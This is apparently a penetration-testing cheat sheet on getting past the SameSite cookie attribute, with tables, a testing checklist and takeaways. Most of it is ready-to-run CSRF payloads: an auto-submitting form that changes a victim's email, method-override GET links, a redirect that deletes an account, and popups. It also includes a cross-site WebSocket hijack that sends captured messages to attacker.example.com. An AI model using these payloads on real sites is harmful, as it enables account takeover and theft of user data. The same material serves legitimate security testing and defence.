# SameSite Cookie Attribute Bypass Techniques

## Behavior Summary

| SameSite Value | Cross-Site POST | Cross-Site GET (top-level) | Cross-Site Subresource |
|---------------|----------------|---------------------------|------------------------|
| `None` (+ Secure) | Sent | Sent | Sent |
| `Lax` | **not** sent | Sent | **not** sent |
| `Strict` | **not** sent | **not** sent | **not** sent |

## Bypass Techniques

### 1. Lax+POST 2-Minute Window (Chrome)

Chrome exception: cookies set w/o explicit `SameSite` (defaulting Lax) — cross-site top-level POST includes cookie for **2 minutes** after set.

**Conditions:** no explicit `SameSite`; cookie set < 2 min ago; top-level navigation (form submit, not fetch/XHR).

```html
<form method="POST" action="https://target.example.com/api/change-email">
    <input name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

Trigger fresh cookie: force re-auth via cookie jar overflow or session expiry, deliver CSRF within 2-min window.

### 2. Method Override — POST to GET Conversion

Frameworks support HTTP method override → GET treated as POST server-side. Lax allows cross-site top-level GET w/ cookies.

```
_method=POST (Rails, Laravel, Flask)
X-HTTP-Method-Override: POST (header)
?_method=DELETE (RESTful frameworks)
```

```html
<a href="https://target.example.com/api/change-email?_method=POST&email=attacker@evil.com">Click here</a>
<script>window.location = 'https://target.example.com/api/change-email?_method=POST&email=attacker@evil.com';</script>
```

### 3. Redirect-Based Bypass

Cross-site 302/303 redirect to target — redirected GET = top-level navigation, includes Lax cookies.

```html
<script>window.location = 'https://target.example.com/redirect?url=/api/delete-account?confirm=true';</script>
```

### 4. Popup window.open()

Top-level `window.open()` sends Lax cookies. For Strict: initial popup omits cookies; subsequent in-popup navigations are same-site and include them.

```javascript
window.open('https://target.example.com/api/action?param=value');
```

### 5. WebSocket SameSite Handling

WebSocket upgrade treated as GET → Lax cookies sent w/ cross-site WS handshakes. CSWSH possible even w/ Lax.

```javascript
let ws = new WebSocket('wss://target.example.com/ws');
ws.onmessage = function(e) {
    fetch('https://attacker.example.com/collect?data=' + encodeURIComponent(e.data));
};
```

### 6. navigator.sendBeacon + fetch keepalive

POST but not top-level navigation → Lax cookies **not** included. Only SameSite=None cookies sent.

```javascript
navigator.sendBeacon('https://target.example.com/api/track', JSON.stringify({data: 'exfiltrated'}));
```

## Decision Tree

| SameSite Value | Goal | Bypass Technique | Success |
|---------------|------|-----------------|---------|
| `Lax` (default) | Cross-site POST | Lax+POST 2-min window | Medium — needs fresh cookie |
| `Lax` (default) | Cross-site POST | `_method=POST` via GET | High — if framework supports |
| `Lax` (default) | Cross-site GET | Top-level nav / redirect | High — by design |
| `Lax` (default) | WebSocket hijack | Direct `new WebSocket()` | High |
| `Lax` (explicit) | Cross-site POST | `_method=POST` via GET | High — if framework supports |
| `Lax` (explicit) | Cross-site POST | Lax+POST 2-min window | None — only default-Lax |
| `Strict` | Any cross-site | Popup + secondary nav | Low — 2-step interaction |
| `Strict` | Any cross-site | Sibling subdomain | Medium |
| `None` + Secure | Any cross-site | No bypass needed | N/A |

## Testing Checklist

1. Check `SameSite` on all session + CSRF cookies — explicit vs. browser default
2. Method override: `GET /endpoint?_method=POST&param=value` — server treat as POST?
3. Lax+POST window: force fresh session, immediately attempt cross-site POST
4. Redirect chains: find open redirects, chain w/ state-changing GET endpoints
5. WebSocket: cross-site WS connection, verify cookies in upgrade
6. Popup: `window.open()` cross-site, check cookies reach target

## Key Takeaways

- Lax+POST 2-min window only for **default**-Lax cookies — explicitly setting `SameSite=Lax` closes this in Chrome
- Method override (`_method`, `X-HTTP-Method-Override`) = most reliable Lax bypass
- WebSocket upgrades bypass Lax — treated as top-level GET
- Strict harder but not impossible — popup two-step flows + same-site subdomains viable
